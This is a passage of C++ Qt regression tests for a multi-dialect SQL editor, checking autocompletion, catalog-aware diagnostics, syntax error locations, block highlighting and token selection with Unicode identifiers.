        {"ac|tive filter LIMIT 1", " LIMIT 1"},
        {"ac|tive filterMore", " filterMore"},
        {"ac|tive_filter LIMIT 1", " LIMIT 1"},
        {"ac| {{snippet: active_filter}}", " {{snippet: active_filter}}"},
        {"ac| /* }} */", " /* }} */"},
        {"ac|,id FROM t", ",id FROM t"},
        {"ac|\n}}", "\n}}"}
    };
    for (const auto &entry : cases) {
        sql = from + "{{snippet: " + entry.first;
        caret = int(sql.indexOf('|'));
        sql.remove(caret, 1);
        ready.clear();
        controller.request(SqlCompletionController::Activation::Manual);
        QTRY_VERIFY(!ready.isEmpty());
        const auto result = qvariant_cast<EditorCompletionResult>(ready.first().first());
        QCOMPARE(result.items.size(), 2);
        const auto &item = result.items.first();
        QCOMPARE(item.cursor, int(item.insertText.size()));
        QCOMPARE(sql.replace(item.begin, item.end - item.begin, item.insertText), inserted + entry.second);
    }
    // Inserting the start of a reference in front of an existing clause
    // must keep that clause. A caret move alone supplies no such evidence.
    sql = from + "{{snippet: acWHERE id = 1";
    caret = int(sql.indexOf("WHERE"));
    controller.noteEdit(caret - 2, 0, 2);
    ready.clear();
    controller.request(SqlCompletionController::Activation::Manual);
    QTRY_VERIFY(!ready.isEmpty());
    const auto typed = qvariant_cast<EditorCompletionResult>(ready.first().first());
    QCOMPARE(typed.items.size(), 2);
    const auto &chosen = typed.items.first();
    QCOMPARE(chosen.cursor, int(chosen.insertText.size() - 1));
    QCOMPARE(sql.replace(chosen.begin, chosen.end - chosen.begin, chosen.insertText), inserted + " WHERE id = 1");

    controller.setSnippets({{QStringLiteral("café-test 🐬"), "normalized"}});
    for (auto tail : {QStringLiteral("-test 🐬}}; SELECT 2"), QStringLiteral("-test 🐬; SELECT 2")}) {
        sql = from + QStringLiteral("{{snippet: cafe\u0301");
        caret = int(sql.size());
        sql += tail;
        ready.clear();
        controller.request(SqlCompletionController::Activation::Manual);
        QTRY_VERIFY(!ready.isEmpty());
        const auto result = qvariant_cast<EditorCompletionResult>(ready.first().first());
        QCOMPARE(result.items.size(), 1);
        const auto &item = result.items.first();
        QCOMPARE(sql.replace(item.begin, item.end - item.begin, item.insertText),
                 from + QStringLiteral("{{snippet: café-test 🐬}}; SELECT 2"));
    }
    controller.setSnippets({{"active_filter", "filter"}});
    for (QString start : {"SELECT '", "SELECT /* ", "SELECT -- ", "SELECT `"}) {
        sql = start + "{{snippet: ac";
        caret = int(sql.size());
        ready.clear();
        controller.request(SqlCompletionController::Activation::Manual);
        QTRY_VERIFY(!ready.isEmpty());
        QVERIFY(qvariant_cast<EditorCompletionResult>(ready.first().first()).items.isEmpty());
    }
}

void WorkbenchRegressionTest::testQualifiedCatalogCompletion() {
    using namespace quesail;
    for (const auto kind : {DatabaseKind::MySQL, DatabaseKind::PostgreSQL, DatabaseKind::Dameng,
                            DatabaseKind::OceanBaseOracle, DatabaseKind::SQLServer}) {
        const bool mysql = kind == DatabaseKind::MySQL;
        const bool pg = kind == DatabaseKind::PostgreSQL;
        auto current = std::make_shared<MetadataSnapshot>();
        current->driver = kind;
        current->database = "app";
        current->schema = mysql ? "app" : pg ? "main" : "MAIN";
        current->searchPath = {current->schema};
        current->caseSensitive = !mysql;
        current->refreshedMs = QDateTime::currentMSecsSinceEpoch();
        current->verified = current->columnsComplete = current->tablesComplete = true;
        MetadataObject table;
        table.kind = "table";
        table.database = current->database;
        table.schema = current->schema;
        table.name = pg ? "orders" : "ORDERS";
        table.columns = {{"local_only", "int"}};
        current->objects.push_back(table);

        QVector<MetadataSnapshotPtr> peers;
        if (kind == DatabaseKind::SQLServer) {
            table.name = QStringLiteral("历史订单记录");
            table.columns = {{QStringLiteral("金额"), "int"}};
            current->objects.push_back(table);
        } else {
            table.schema = pg ? "stage" : "STAGE";
            table.columns = {{"MixedCase", "varchar(20)"}, {"UPPER_COL", "int"}};
            if (mysql) {
                auto remote = std::make_shared<MetadataSnapshot>(*current);
                remote->database = remote->schema = table.database = table.schema;
                remote->searchPath = {remote->database};
                remote->objects = {table};
                peers.push_back(remote);
            } else {
                current->objects.push_back(table);
            }
        }
        QString sql;
        int caret = 0;
        SqlCompletionController controller([&] { return std::make_pair(sql, caret); });
        controller.setContext(kind, current->database, current->schema, false);
        controller.setMetadataSnapshot(current, peers);
        QSignalSpy ready(&controller, &SqlCompletionController::ready);
        const auto request = [&](QString marked) {
            caret = int(marked.indexOf('|'));
            sql = marked.remove(caret, 1);
            ready.clear();
            controller.request(SqlCompletionController::Activation::Manual);
            QTRY_VERIFY(!ready.isEmpty());
        };
        const auto apply = [&](const QString &label) {
            if (ready.isEmpty()) return QString{};
            const auto result = qvariant_cast<EditorCompletionResult>(ready.first().first());
            for (const auto &item : result.items)
                if (item.label == label)
                    return QString(sql).replace(item.begin, item.end - item.begin, item.insertText);
            return QString{};
        };
        if (kind == DatabaseKind::SQLServer) {
            request("SELECT * FROM 订单|");
            QCOMPARE(apply(table.name), QStringLiteral("SELECT * FROM 历史订单记录"));
            request("SELECT 金| FROM 历史订单记录");
            QCOMPARE(apply("金额"), QStringLiteral("SELECT 金额 FROM 历史订单记录"));
            continue;
        }
        request("SELECT * FROM sta|");
        QCOMPARE(apply(table.schema), pg ? QStringLiteral("SELECT * FROM stage.")
                                         : QStringLiteral("SELECT * FROM STAGE."));
        request("/* 😀 */ SELECT * FROM stage.ord|rs");
        QCOMPARE(apply(table.name), QStringLiteral("/* 😀 */ SELECT * FROM stage.") + table.name);
        request("SELECT o.| FROM stage.orders o");
        QVERIFY(apply("local_only").isEmpty());
        QCOMPARE(apply("MixedCase"), mysql ? QStringLiteral("SELECT o.MixedCase FROM stage.orders o")
                                           : QStringLiteral("SELECT o.\"MixedCase\" FROM stage.orders o"));
        if (mysql) QCOMPARE(apply("UPPER_COL"), QStringLiteral("SELECT o.UPPER_COL FROM stage.orders o"));
    }
}

void WorkbenchRegressionTest::testDesktopCatalogCompletion() {
    using namespace quesail;
    for (auto kind : {DatabaseKind::Oracle, DatabaseKind::Dameng, DatabaseKind::OceanBaseOracle}) {
        auto snapshot = std::make_shared<MetadataSnapshot>();
        snapshot->driver = kind;
        snapshot->database = "app";
        snapshot->schema = "APP";
        snapshot->searchPath = {snapshot->schema};
        snapshot->refreshedMs = QDateTime::currentMSecsSinceEpoch();
        snapshot->verified = snapshot->columnsComplete = snapshot->tablesComplete = true;
        MetadataObject sequence;
        sequence.database = snapshot->database;
        sequence.schema = snapshot->schema;
        sequence.kind = "sequence";
        sequence.name = "ENTRY_SEQ";
        sequence.comments = QStringLiteral("业务流水号");
        snapshot->objects.push_back(sequence);
        auto sql = QStringLiteral("/* 流水😀 */ SELECT entry_seq.nextval FROM dual");
        const int begin = int(sql.indexOf("nextval"));
        int caret = begin + 2;
        SqlCompletionController controller([&] { return std::make_pair(sql, caret); });
        controller.setAutoTriggerDelayMs(0);
        controller.setContext(kind, snapshot->database, snapshot->schema, false);
        controller.setMetadataSnapshot(snapshot, {});
        QSignalSpy ready(&controller, &SqlCompletionController::ready);
        controller.request(SqlCompletionController::Activation::Manual);
        QTRY_VERIFY(!ready.isEmpty());
        const auto result = qvariant_cast<EditorCompletionResult>(ready.first().first());
        const auto member = std::find_if(result.items.cbegin(), result.items.cend(), [](const auto &item) {
            return item.kind == "sequence" && item.label == "NEXTVAL";
        });
        QVERIFY(member != result.items.cend());
        QCOMPARE(member->comment, sequence.comments);
        QCOMPARE(member->begin, begin);
        QCOMPARE(member->end, begin + 7);
        QCOMPARE(member->insertText, QStringLiteral("NEXTVAL"));

        using Trigger = SqlCompletionController::Activation;
        const auto checkSequence = [&](Trigger trigger, const QString &label, bool expected) {
            ready.clear();
            controller.request(trigger);
            QTRY_VERIFY(!ready.isEmpty());
            const auto reply = qvariant_cast<EditorCompletionResult>(ready.first().first());
            QCOMPARE(reply.explicitRequest, trigger == Trigger::Manual);
            QCOMPARE(std::any_of(reply.items.cbegin(), reply.items.cend(), [&](const auto &item) {
                return item.kind == "sequence" && item.label == label;
            }), expected);
        };
        controller.setSuggestSequenceNames(false);
        checkSequence(Trigger::Automatic, "NEXTVAL", true);
        sql = QStringLiteral("SELECT ent FROM dual");
        caret = int(sql.indexOf(" FROM"));
        checkSequence(Trigger::Automatic, "ENTRY_SEQ", false);
        checkSequence(Trigger::Manual, "ENTRY_SEQ", true);
        controller.setSuggestSequenceNames(true);
        checkSequence(Trigger::Automatic, "ENTRY_SEQ", true);
    }
    for (auto kind : {DatabaseKind::Trino, DatabaseKind::StarRocks, DatabaseKind::Doris}) {
        auto current = std::make_shared<MetadataSnapshot>();
        current->driver = kind;
        current->database = "sales.shared";
        current->schema = "shared";
        current->searchPath = {current->schema};
        current->refreshedMs = QDateTime::currentMSecsSinceEpoch();
        current->verified = current->columnsComplete = current->tablesComplete = true;
        MetadataObject table;
        table.kind = "table";
        table.database = current->database;
        table.schema = current->schema;
        table.name = "sales_users";
        current->objects.push_back(table);
        auto archive = std::make_shared<MetadataSnapshot>(*current);
        archive->database = kind == DatabaseKind::Trino ? "archive" : "archive.shared";
        archive->objects.clear();
        const QString quote = kind == DatabaseKind::Trino ? "\"" : "`";
        const QString embedded = "with" + quote + "quote";
        table.database = archive->database;
        for (const auto &name : QStringList{"archived_users", "order", "arch-2026", embedded}) {
            table.name = name;
            archive->objects.push_back(table);
        }
        MetadataObject catalog;
        catalog.kind = "database";
        catalog.name = catalog.database = "unloaded";
        current->objects.push_back(catalog);
        auto invalid = std::make_shared<MetadataSnapshot>(*archive);
        invalid->invalidated = true;
        invalid->objects.first().name = "obsolete";

        QString sql;
        int caret = 0;
        SqlCompletionController controller([&] { return std::make_pair(sql, caret); });
        controller.setContext(kind, current->database, current->schema, false);
        controller.setMetadataSnapshot(current, {invalid, archive});
        QSignalSpy ready(&controller, &SqlCompletionController::ready);
        const auto request = [&](QString input) {
            caret = int(input.indexOf('|'));
            sql = input.remove(caret, 1);
            ready.clear();
            controller.request(SqlCompletionController::Activation::Manual);
        };
        const auto apply = [&](const QString &label) {
            const auto result = qvariant_cast<EditorCompletionResult>(ready.first().first());
            for (const auto &item : result.items)
                if (item.label == label)
                    return QString(sql).replace(item.begin, item.end - item.begin, item.insertText);
            return QString{};
        };
        const QString from = QStringLiteral("/* 😀 */ SELECT * FROM archive.");
        const auto path = from + "shared.";
        request(from + "sh|ared");
        QTRY_VERIFY(!ready.isEmpty());
        QCOMPARE(apply("shared"), from + "shared");
        request(path + "ar|chived_users WHERE 1=1");
        QTRY_VERIFY(!ready.isEmpty());
        QCOMPARE(apply("archived_users"), path + "archived_users WHERE 1=1");
        QCOMPARE(apply("arch-2026"), path + quote + "arch-2026" + quote + " WHERE 1=1");
        request(path + "|");
        QTRY_VERIFY(!ready.isEmpty());
        QVERIFY(apply("sales_users").isEmpty());
        QVERIFY(apply("obsolete").isEmpty());
        QCOMPARE(apply("order"), path + quote + "order" + quote);
        QCOMPARE(apply(embedded), path + quote + "with" + quote + quote + "quote" + quote);
        request(path + quote + "ar|chived_users" + quote);
        QTRY_VERIFY(!ready.isEmpty());
        QCOMPARE(apply("archived_users"), path + quote + "archived_users" + quote);
        request(path + quote + "ar|");
        QTRY_VERIFY(!ready.isEmpty());
        QCOMPARE(apply("archived_users"), path + quote + "archived_users" + quote);
        request("SELECT * FROM unloaded.|");
        QTRY_VERIFY(!ready.isEmpty());
        QVERIFY(apply("shared").isEmpty());
        request(path + "/* 备注 */ ar|");
        QTRY_VERIFY(!ready.isEmpty());
        QCOMPARE(apply("archived_users"), path + "/* 备注 */ archived_users");
        request("SELECT * FROM missing.shared.|");
        QTRY_VERIFY(!ready.isEmpty());
        QVERIFY(apply("sales_users").isEmpty() && apply("archived_users").isEmpty());
        request(path + "bi|");
        QTRY_VERIFY(!ready.isEmpty());
        QVERIFY(apply("BITMAP_UNION").isEmpty());
    }
}

void WorkbenchRegressionTest::testSqlServerRoutineCompletion() {
    using namespace quesail;
    auto local = std::make_shared<MetadataSnapshot>();
    local->driver = DatabaseKind::SQLServer;
    local->profileId = "offline";
    local->identity = "reporting";
    local->database = "app";
    local->schema = "dbo";
    local->searchPath = {local->schema};
    local->refreshedMs = QDateTime::currentMSecsSinceEpoch();
    local->verified = local->tablesComplete = local->columnsComplete = true;
    auto archive = std::make_shared<MetadataSnapshot>(*local);
    archive->database = "archive";
    MetadataObject proc;
    proc.database = archive->database;
    proc.schema = "billing";
    proc.name = "archive_save_tax";
    proc.kind = "procedure";
    proc.comments = QStringLiteral("保存税额");
    archive->objects.push_back(proc);
    auto other = std::make_shared<MetadataSnapshot>(*archive);
    other->identity = "another-server";
    other->objects[0].name = "archive_secret_tax";
    QString text = QStringLiteral("/* 归档😀 */ EXEC @rc = [archive]..[ast] @amount = 2");
    const int caret = int(text.indexOf("] @amount"));
    SqlCompletionController controller([&] { return std::make_pair(text, caret); });
    controller.setContext(DatabaseKind::SQLServer, "app", "dbo", false);
    controller.setMetadataSnapshot(local, {other, archive});
    QSignalSpy ready(&controller, &SqlCompletionController::ready);
    controller.request(SqlCompletionController::Activation::Manual);
    QTRY_VERIFY(!ready.isEmpty());
    const auto result = qvariant_cast<EditorCompletionResult>(ready.first().first());
    const auto item = std::find_if(result.items.cbegin(), result.items.cend(), [](const auto &entry) {
        return entry.kind == "procedure" && entry.label == "billing.archive_save_tax";
    });
    QVERIFY(item != result.items.cend());
    QVERIFY(std::none_of(result.items.cbegin(), result.items.cend(), [](const auto &entry) {
        return entry.label.contains("secret");
    }));
    QCOMPARE(item->comment, proc.comments);
    QCOMPARE(item->cursor, int(item->insertText.size()));
    QCOMPARE(text.mid(item->begin, item->end - item->begin), QStringLiteral(".[ast]"));
    text.replace(item->begin, item->end - item->begin, item->insertText);
    QCOMPARE(text, QStringLiteral("/* 归档😀 */ EXEC @rc = [archive].[billing].[archive_save_tax] @amount = 2"));
}

void WorkbenchRegressionTest::testSqlServerDatabaseDiagnostics() {
    using namespace quesail;
    const auto database = [](const QString &name, const QString &field) {
        auto data = std::make_shared<MetadataSnapshot>();
        data->driver = DatabaseKind::SQLServer;
        data->profileId = "report";
        data->identity = "same-server";
        data->database = name;
        data->schema = "dbo";
        data->searchPath = {"dbo"};
        data->refreshedMs = QDateTime::currentMSecsSinceEpoch();
        data->verified = data->tablesComplete = data->columnsComplete = true;
        MetadataObject table;
        table.kind = "table";
        table.database = name;
        table.schema = "dbo";
        table.name = "stock";
        table.columns = {{field, "int", {}, 1}};
        data->objects.push_back(table);
        return data;
    };
    const auto local = database("app", "qty");
    const auto remote = database("archive", "old_qty");
    const auto unrelated = database("archive", "qty");
    unrelated->identity = "another-server";
    SqlEditor editor;
    editor.setDiagnosticContext(DatabaseKind::SQLServer, "app", "dbo");
    const QString sql = QStringLiteral("/* 订单😀 */ USE [archive]; SELECT qty FROM dbo.stock;");
    editor.setPlainText(sql);
    editor.setMetadataSnapshot(local, {unrelated, remote});
    QTRY_COMPARE(editor.diagnostics().size(), 1);
    const auto mark = editor.diagnostics().front();
    QVERIFY(mark.metadata);
    QCOMPARE(sql.mid(mark.begin, mark.end - mark.begin), QString("qty"));
    editor.setMetadataSnapshot(local, {unrelated});
    QTRY_VERIFY(editor.diagnostics().isEmpty());
    const auto cancel = std::make_shared<std::atomic_bool>(false);
    for (const auto &query : {"USE archive\nGO\nSELECT qty FROM dbo.stock;", "SELECT qty FROM archive.dbo.stock;",
                              "USE archive; SELECT old_qty FROM app.dbo.stock;"}) {
        const auto checked = checkEditorSql(query, DatabaseKind::SQLServer, "app", "dbo", cancel, local,
                                            false, {}, {remote});
        QCOMPARE(checked.diagnostics.size(), 1);
        QVERIFY(checked.diagnostics.front().metadata);
    }
    const auto valid = checkEditorSql("USE archive; SELECT old_qty FROM dbo.stock;", DatabaseKind::SQLServer,
                                      "app", "dbo", cancel, local, false, {}, {remote});
    QVERIFY(valid.diagnostics.isEmpty());
}

void WorkbenchRegressionTest::testDialectQueryCatalogDiagnostics() {
    using namespace quesail;
    const auto cancel = std::make_shared<std::atomic_bool>(false);
    const auto snapshot = [](DatabaseKind driver) {
        auto data = std::make_shared<MetadataSnapshot>();
        data->driver = driver;
        data->database = "app";
        data->schema = driver == DatabaseKind::Dameng ? "DEMO" : "main";
        data->searchPath = {data->schema};
        data->caseSensitive = driver != DatabaseKind::DuckDb;
        data->refreshedMs = QDateTime::currentMSecsSinceEpoch();
        data->verified = data->tablesComplete = data->columnsComplete = true;
        MetadataObject table;
        table.kind = "table";
        table.database = data->database;
        table.schema = data->schema;
        table.name = driver == DatabaseKind::Dameng ? "STOCK" : "stock";
        table.columns = {{driver == DatabaseKind::Dameng ? "QTY" : "qty", "int", {}, 1}};
        data->objects.push_back(table);
        return data;
    };
    const auto marked = [&](DatabaseKind driver, const QString& sql) {
        const auto data = snapshot(driver);
        const auto checked = checkEditorSql(sql, driver, data->database, data->schema, cancel, data);
        QStringList names;
        for (const auto& d : checked.diagnostics)
            if (d.metadata) names << sql.mid(d.begin, d.end - d.begin);
        return names;
    };
    constexpr auto duck = DatabaseKind::DuckDb;
    QCOMPARE(marked(duck, "/* 订单😀 */ FROM s:stock SELECT s.bad"), QStringList{"s.bad"});
    QCOMPARE(marked(duck, "FROM stock WHERE missing = 1"), QStringList{"missing"});
    QCOMPARE(marked(duck, "FROM stock SELECT qty; SELECT bad FROM stock"), QStringList{"bad"});
    QCOMPARE(marked(duck, "FROM missing"), QStringList{"missing"});
    QVERIFY(marked(duck, "FROM s:stock SELECT total:s.qty ORDER BY total").isEmpty());
    QVERIFY(marked(duck, "FROM stock WHERE; SELECT bad FROM stock").isEmpty());
    constexpr auto pg = DatabaseKind::PostgreSQL;
    QCOMPARE(marked(pg, "/* A */ TABLE missing; SELECT bad FROM stock"), (QStringList{"missing", "bad"}));
    QCOMPARE(marked(pg, "VALUES (1); SELECT bad FROM stock"), QStringList{"bad"});
    QVERIFY(marked(pg, "FROM stock SELECT qty; SELECT bad FROM stock").isEmpty());
    constexpr auto dm = DatabaseKind::Dameng;
    QCOMPARE(marked(dm, "SELECT TOP 5 bad FROM stock"), QStringList{"bad"});
    QCOMPARE(marked(dm, "SELECT s.qty FROM demo.stock s JOIN demo.stock t ON s.qty=t.缺失"), QStringList{"t.缺失"});
    QCOMPARE(marked(dm, "UPDATE stock SET bad = 1 WHERE qty=1"), QStringList{"bad"});
    QVERIFY(marked(dm, "SELECT s.qty FROM demo.stock s").isEmpty());
}

void WorkbenchRegressionTest::testEditorSyntaxLocations() {
    const auto cancel = std::make_shared<std::atomic_bool>(false);
    const QString sql = QStringLiteral("SELECT '快递😀' WHERE 1 = AND 2 = 3;\r\nSELECT 1 WHERE 2 =   \n");
    const auto checked = checkEditorSql(sql, quesail::DatabaseKind::PostgreSQL, {}, {}, cancel);
    QCOMPARE(checked.diagnostics.size(), 2);
    const auto first = checked.diagnostics.front();
    QCOMPARE(first.begin, int(sql.indexOf("AND")));
    QCOMPARE(first.end, first.begin + 3);
    QVERIFY(first.message.contains("AND") && first.message.contains("表达式"));
    const auto last = checked.diagnostics.back();
    QCOMPARE(last.begin, int(sql.lastIndexOf('=')));
    QCOMPARE(last.end, last.begin + 1);
    const QString unknown = QStringLiteral("SELECT \"未知.别名\".id FROM jobs j");
    const auto result = checkEditorSql(unknown, quesail::DatabaseKind::PostgreSQL, {}, {}, cancel);
    QCOMPARE(result.diagnostics.size(), 1);
    const auto mark = result.diagnostics.front();
    QCOMPARE(unknown.mid(mark.begin, mark.end - mark.begin), QStringLiteral("\"未知.别名\""));
    QVERIFY(mark.error && mark.message.contains("作用域"));
}

void WorkbenchRegressionTest::testPostgresDateCastAndCteCompletion() {
    // PostgreSQL DATE_TRUNC + ::DATE / ::pg_catalog.date and CTE completion.
    const auto compiled = quesail::sql::compiler::compile(
        quesail::sql::compiler::Dialect::PostgreSQL,
        "SELECT DATE_TRUNC('year', CURRENT_DATE)::DATE, CURRENT_DATE::pg_catalog.date;");
    QVERIFY(compiled);
    QVERIFY(compiled->syntaxValid);

    const std::string cteSql = "WITH active_users AS (SELECT 1 AS id) SELECT * FROM act";
    const auto completed = quesail::sql::compiler::completeSql(
        quesail::sql::compiler::Dialect::PostgreSQL, cteSql, cteSql.size());
    const bool hasCte = std::any_of(completed.items.cbegin(), completed.items.cend(), [](const auto &item) {
        return item.label == "active_users";
    });
    QVERIFY(hasCte);
}

void WorkbenchRegressionTest::testSqlBlockPairs() {
    SqlEditor editor;
    editor.setDiagnosticContext(quesail::DatabaseKind::MySQL);
    const auto sql = QChar(0xfeff) + QStringLiteral("/* 示例😀 */ BEGIN\n IF active THEN\n SELECT 'END IF';\n END IF;\nEND;");
    editor.setPlainText(sql);
    const auto moveTo = [&](int at) {
        QTextCursor cursor(editor.document());
        cursor.setPosition(at);
        editor.setTextCursor(cursor);
    };
    const auto highlighted = [&] {
        QStringList result;
        for (const auto &mark : editor.extraSelections())
            if (mark.format.background().color() == QColor("#d6eaff"))
                result.push_back(mark.cursor.selectedText());
        return result;
    };
    moveTo(int(sql.indexOf("IF active")) + 1);
    QTRY_COMPARE(highlighted(), QStringList({"IF", "END IF"}));
    moveTo(int(sql.indexOf("'END IF'")) + 2);
    QTRY_VERIFY(highlighted().isEmpty());
    moveTo(int(sql.lastIndexOf("END;")) + 1);
    QTRY_COMPARE(highlighted(), QStringList({"BEGIN", "END"}));
}

void WorkbenchRegressionTest::testSqlServerTokenSelection() {
    using namespace quesail;
    const auto select = [](DatabaseKind kind, QString sql) {
        const int offset = int(sql.indexOf('|'));
        sql.remove(offset, 1);
        SqlEditor editor;
        editor.setDiagnosticContext(kind);
        editor.resize(780, 180);
        editor.setPlainText(sql);
        editor.show();
        QCoreApplication::processEvents();
        QTextCursor target(editor.document());
        target.setPosition(offset);
        const auto point = editor.cursorRect(target).center() + QPoint(1, 0);
        QTest::mouseDClick(editor.viewport(), Qt::LeftButton, Qt::NoModifier, point);
        return editor.textCursor().selectedText();
    };
    const auto tsql = DatabaseKind::SQLServer;
    QCOMPARE(select(tsql, "/* 数据😀 */ SELECT * FROM tempdb..#st|age AS s;"), QString("#stage"));
    QCOMPARE(select(tsql, "SELECT * FROM |##shared;"), QString("##shared"));
    QCOMPARE(select(tsql, "SELECT * FROM #|#shared;"), QString("##shared"));
    QCOMPARE(select(tsql, "SELECT * FROM #12|3;"), QString("#123"));
    QCOMPARE(select(tsql, "SELECT * FROM [#daily sta|ge];"), QString("#daily stage"));
    QCOMPARE(select(tsql, "SELECT * FROM [##st]]a|ge];"), QString("##st]]age"));
    QCOMPARE(select(tsql, "SELECT * FROM #临|时表;"), QString("#临时表"));
    QCOMPARE(select(tsql, "SELECT @it|ems.id;"), QString("@items"));
    QCOMPARE(select(tsql, "SELECT @@ROW|COUNT;"), QString("@@ROWCOUNT"));
    QCOMPARE(select(tsql, "SELECT @items.i|d;"), QString("id"));
    QCOMPARE(select(tsql, "SELECT '#st|age';"), QString("stage"));
    QCOMPARE(select(tsql, "/* nested /* x */\n #st|age */ SELECT 1;"), QString("stage"));
    QCOMPARE(select(tsql, "SELECT 1; -- #st|age"), QString("stage"));
    QCOMPARE(select(DatabaseKind::MySQL, "SELECT 1; #st|age"), QString("stage"));
}

void WorkbenchRegressionTest::testDashedRelationCompletion() {
    using namespace quesail;
    for (const auto kind : {DatabaseKind::PostgreSQL, DatabaseKind::Kingbase}) {
        ConnectionProfile profile;
        profile.driver = kind;
        profile.database = "app-test";
        CatalogNode node;
        node.database = profile.database;
        node.schema = "sales-region";
        node.object = "orders-items";
        node.kind = "table";
        const QString path = QStringLiteral("\"sales-region\".\"orders-items\"");
        QVERIFY(previewSql(profile, node).contains(path));

        auto snapshot = std::make_shared<MetadataSnapshot>();
        snapshot->driver = kind;
        snapshot->database = node.database;
        snapshot->schema = node.schema;
        snapshot->searchPath = {node.schema};
        snapshot->verified = snapshot->columnsComplete = snapshot->tablesComplete = true;
        snapshot->refreshedMs = QDateTime::currentMSecsSinceEpoch();
        MetadataObject table;
        table.kind = node.kind;
        table.database = node.database;
        table.schema = node.schema;
        table.name = node.object;
        snapshot->objects.push_back(table);
        const auto head = QStringLiteral("/* 订单😀 */ SELECT * FROM ");
        const auto sql = head + "sales-region.or WHERE true";
        const auto caret = int(sql.indexOf(" WHERE"));
        SqlCompletionController controller([&] { return std::make_pair(sql, caret); });
        controller.setContext(kind, node.database, node.schema, false);
        controller.setMetadataSnapshot(snapshot, {});
        QSignalSpy ready(&controller, &SqlCompletionController::ready);
        controller.request(SqlCompletionController::Activation::Manual);
        QTRY_VERIFY(!ready.isEmpty());
        const auto result = qvariant_cast<EditorCompletionResult>(ready.first().first());
        const auto match = std::find_if(result.items.cbegin(), result.items.cend(), [&](const auto &item) {
            return item.kind == "table" && item.insertText == path;
        });
        QVERIFY(match != result.items.cend());
        QCOMPARE(QString(sql).replace(match->begin, match->end - match->begin, match->insertText),
                 head + path + " WHERE true");
    }
}

void WorkbenchRegressionTest::testClientParameterCompletion() {
    using namespace quesail;
    for (auto kind : {DatabaseKind::MySQL, DatabaseKind::MariaDB, DatabaseKind::TiDB, DatabaseKind::SQLServer}) {
        const bool tsql = kind == DatabaseKind::SQLServer;
        auto snapshot = std::make_shared<MetadataSnapshot>();
        snapshot->driver = kind;
        snapshot->database = "app";
        snapshot->schema = tsql ? "dbo" : "app";
        snapshot->searchPath = {snapshot->schema};
        snapshot->verified = snapshot->columnsComplete = snapshot->tablesComplete = true;
        snapshot->refreshedMs = QDateTime::currentMSecsSinceEpoch();
        MetadataObject table;
        table.kind = "table";
        table.database = snapshot->database;
        table.schema = snapshot->schema;
        table.name = "users";
        table.columns = {{"id", "int"}, {"name", "text"}};
        snapshot->objects.push_back(table);
        QString sql;
        int caret = 0;
        SqlCompletionController controller([&] { return std::make_pair(sql, caret); });
        controller.setContext(kind, snapshot->database, snapshot->schema, false);
        controller.setMetadataSnapshot(snapshot, {});
        QSignalSpy ready(&controller, &SqlCompletionController::ready);
        const QStringList markers = tsql ? QStringList{"?"} : QStringList{"{{ 用户 }}", "{{ 客户.订单2.编号 }}", "?12"};
        for (const auto &marker : markers) {
            const QString lead = QStringLiteral("/* 😀 */ SELECT count(*) FROM users WHERE id=") + marker;
            for (const auto &head : {lead + "; SELECT u.", lead + " AND "}) {
                const QString tail = head.endsWith('.') ? " FROM users u" : " IS NOT NULL";
                sql = head + "na" + tail;
                caret = int(head.size()) + 2;
                ready.clear();
                controller.request(SqlCompletionController::Activation::Manual);
                QTRY_VERIFY(!ready.isEmpty());
                const auto result = qvariant_cast<EditorCompletionResult>(ready.first().first());
                const auto field = std::find_if(result.items.cbegin(), result.items.cend(), [](const auto &item) {
                    return item.kind == "column" && item.label == "name";
                });
                QVERIFY2(field != result.items.cend(), qPrintable(sql));
                QCOMPARE(sql.replace(field->begin, field->end - field->begin, field->insertText), head + "name" + tail);
            }
        }
    }
}

void WorkbenchRegressionTest::testTargetColumnComments() {
    using namespace quesail;
    for (auto kind : {DatabaseKind::SQLServer, DatabaseKind::MySQL, DatabaseKind::PostgreSQL, DatabaseKind::Kingbase}) {
        auto snapshot = std::make_shared<MetadataSnapshot>();
        snapshot->driver = kind;
        snapshot->database = "app";
        snapshot->schema = kind == DatabaseKind::SQLServer ? "dbo" : kind == DatabaseKind::MySQL ? "app" : "public";
        snapshot->searchPath = {snapshot->schema};
        snapshot->verified = snapshot->columnsComplete = snapshot->tablesComplete = true;
        snapshot->refreshedMs = QDateTime::currentMSecsSinceEpoch();
        MetadataObject table;
        table.kind = "table";
        table.database = snapshot->database;
        table.schema = snapshot->schema;
        table.name = "users";
        table.columns = {{"id", "int"}, {"name", "text"}};
        table.columns[0].comments = "identifier";
        table.columns[1].comments = QString::fromUtf8("客户名称");
        snapshot->objects.push_back(table);
        table.name = "orders";
        table.columns[1].comments = "order title";
        snapshot->objects.push_back(table);
        QString sql;
        int cursor = 0;
        SqlCompletionController controller([&] { return std::make_pair(sql, cursor); });
        controller.setContext(kind, snapshot->database, snapshot->schema, false);
        controller.setMetadataSnapshot(snapshot, {});
        QSignalSpy ready(&controller, &SqlCompletionController::ready);
        for (const auto *statement : {"SELECT u.na| FROM users u JOIN orders o ON u.id=o.id",
                                      "WITH t AS (SELECT name FROM users) SELECT t.na| FROM t",
                                      "SELECT t.na| FROM (SELECT * FROM users) t",
                                      "UPDATE users SET id=1, na|", "INSERT INTO users (na|) VALUES ('x')",
                                      "ALTER TABLE users DROP COLUMN na|", "CREATE INDEX idx ON users (na|)",
                                      "CREATE TABLE notes (title varchar(30) REFERENCES users(na|))"}) {
            sql = QString::fromLatin1(statement);
            cursor = int(sql.indexOf('|'));
            sql.remove(cursor, 1);
            ready.clear();
            controller.request(SqlCompletionController::Activation::Manual);
            QTRY_VERIFY(!ready.isEmpty());
            const auto result = qvariant_cast<EditorCompletionResult>(ready.first().first());
            const auto field = std::find_if(result.items.cbegin(), result.items.cend(), [](const auto &item) {
                return item.kind == "column" && item.label == "name";
            });
            QVERIFY2(field != result.items.cend(), statement);
            QCOMPARE(field->comment, QString::fromUtf8("客户名称"));
            QCOMPARE(field->insertText, QString("name"));
        }
    }
}

void WorkbenchRegressionTest::testNamedSqlFolds() {
    struct FoldEditor : SqlEditor {
        using SqlTextView::disableFolding;
        using SqlTextView::foldAllBlocks;
        using SqlTextView::foldCurrentBlock;
        using SqlTextView::unfoldAllBlocks;
        bool hasFoldActions() {
            QMenu menu;
            QContextMenuEvent event(QContextMenuEvent::Keyboard, QPoint(), QPoint());
            addFoldActions(menu, event);
            return !menu.isEmpty();
        }
    };
    // The immediate keyboard path and the delayed outline must leave
    // subsequent SQL visible, even on a line shared with a closing token.
    for (const auto &tail : {QStringLiteral("WHERE id IN (\n 1,\n 2\n) AND x=1;"),
